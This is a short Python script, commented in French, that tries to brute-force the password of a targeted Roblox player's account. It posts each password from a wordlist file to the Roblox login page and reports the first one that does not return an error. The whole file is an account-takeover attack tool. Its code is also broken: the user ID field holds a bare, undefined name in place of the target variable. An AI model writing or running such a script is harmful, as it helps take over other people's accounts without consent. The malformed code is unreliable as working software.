import requests

# URL de la page de connexion de Roblox
login_url = 'https://www.roblox.com/login'

# Identifiant du joueur cible
target_user_id = '123456789'  # Remplace par l'identifiant du joueur cible


# Chemin vers le fichier contenant les mots de passe à essayer
password_file = 'passwords.txt'

# Lire les mots de passe depuis le fichier
with open(password_file, 'r') as file:
    passwords = file.readlines()

# Boucle à travers chaque mot de passe
for password in passwords:
    password = password.strip()
    print(f"Trying password: {password}")

    # Données de la requête POST
    data = {
        'ctoken': '',
        'cpassword': password,
        'userId': Felixyongbbokari   # Inclure l'identifiant du joueur cible
    }

    # Envoyer la requête POST
    response = requests.post(login_url, data=data)

    # Vérifier si la connexion a réussi
    if 'errorMessage' not in response.text:
        print(f"Success! Password is: {password}")
        break  # Sortir de la boucle dès que le mot de passe correct est trouvé
    else:
        print(f"Failed with password: {password}")
